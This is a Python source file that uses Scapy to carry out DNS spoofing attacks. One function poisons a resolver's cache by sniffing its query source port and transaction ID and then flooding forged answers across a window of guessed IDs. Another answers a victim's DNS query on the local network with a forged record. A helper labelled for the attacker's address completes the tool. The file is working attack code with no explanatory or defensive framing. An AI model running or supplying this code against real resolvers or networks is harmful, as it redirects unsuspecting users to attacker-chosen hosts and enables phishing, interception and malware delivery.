import time
import socket
from scapy.all import (
    IP, UDP, DNS, DNSQR, DNSRR, send, sr1, sniff, conf, get_if_addr,
)


def ask_resolver(domain: str, resolver_ip: str, timeout: int = 3):
    ans = sr1(IP(dst=resolver_ip) / UDP(dport=53) /
              DNS(rd=1, qd=DNSQR(qname=domain)),
              timeout=timeout, verbose=0)
    if ans and ans.haslayer(DNS) and ans[DNS].ancount:
        an = ans[DNS].an
        if hasattr(an, "rdata"):
            return an.rdata
    return None


def _spoof_reply(resolver_ip, auth_ip, sport, txid, domain, fake_ip, ttl=600):
    return (IP(src=auth_ip, dst=resolver_ip) /
            UDP(sport=53, dport=sport, chksum=0) /
            DNS(id=txid, qr=1, qd=DNSQR(qname=domain),
                an=DNSRR(rrname=domain, type="A", rdata=fake_ip, ttl=ttl)))


def poison_race(resolver_ip: str, auth_ip: str, domain: str, fake_ip: str,
                src_port_hint: int | None = None, timeout: int = 5,
                txid_window: int = 512) -> bool:
    current = ask_resolver(domain, resolver_ip)
    if current == fake_ip:
        print(f"[*] {domain} already points to {fake_ip}")
        return True
    if current is not None:
        print(f"[*] {domain} currently cached as {current}; forcing refresh")

    send(IP(dst=resolver_ip) / UDP(dport=53) /
         DNS(rd=1, qd=DNSQR(qname=domain)), verbose=0)

    captured = {}

    def cb(p):
        if not (p.haslayer(UDP) and p.haslayer(DNS)):
            return
        if p[UDP].dport != 53:
            return
        if p[IP].src != resolver_ip or p[IP].dst != auth_ip:
            return
        dns = p[DNS]
        if dns.qd is None:
            return
        qname = dns.qd.qname.decode(errors="ignore").rstrip(".")
        if qname == domain:
            captured["sport"] = p[UDP].sport
            captured["txid"] = dns.id

    sniff(iface=conf.iface,
          filter=f"udp and src host {resolver_ip} and dst host {auth_ip} and dst port 53",
          prn=cb, timeout=timeout, store=False)

    sport = captured.get("sport", src_port_hint)
    txid = captured.get("txid", 0)
    if sport is None:
        print("[-] could not observe resolver source port")
        return False

    base = bytearray(bytes(_spoof_reply(resolver_ip, auth_ip, sport, txid,
                                        domain, fake_ip)))
    txid_off = 28
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    half = txid_window // 2
    for off in range(-half, half):
        t = (txid + off) & 0xFFFF
        base[txid_off:txid_off + 2] = t.to_bytes(2, "big")
        s.sendto(base, (resolver_ip, 0))
    s.close()

    time.sleep(0.5)
    got = ask_resolver(domain, resolver_ip)
    return got == fake_ip


def spoof_via_mitm(victim_ip: str, resolver_ip: str, domain: str, fake_ip: str,
                   timeout: int = 10, ttl: int = 600) -> bool:
    result = {"ok": False}

    def cb(p):
        if not (p.haslayer(IP) and p.haslayer(UDP) and p.haslayer(DNS)):
            return
        if p[IP].src != victim_ip or p[IP].dst != resolver_ip:
            return
        if p[UDP].dport != 53:
            return
        dns = p[DNS]
        if dns.qr != 0 or dns.qd is None:
            return
        qname = dns.qd.qname.decode(errors="ignore").rstrip(".")
        if qname != domain:
            return
        reply = (IP(src=resolver_ip, dst=victim_ip) /
                 UDP(sport=53, dport=p[UDP].sport) /
                 DNS(id=dns.id, qr=1, qd=DNSQR(qname=domain),
                     an=DNSRR(rrname=domain, type="A", rdata=fake_ip, ttl=ttl)))
        send(reply, verbose=0)
        result["ok"] = True
        print(f"[+] spoofed {domain} -> {fake_ip} to {victim_ip}")

    print(f"[*] Waiting for {victim_ip} to query {domain} via {resolver_ip}...")
    sniff(iface=conf.iface,
          filter=f"udp port 53 and src host {victim_ip} and dst host {resolver_ip}",
          prn=cb, stop_filter=lambda p: result["ok"],
          timeout=timeout, store=False)
    return result["ok"]


def attacker_ip() -> str:
    return get_if_addr(conf.iface)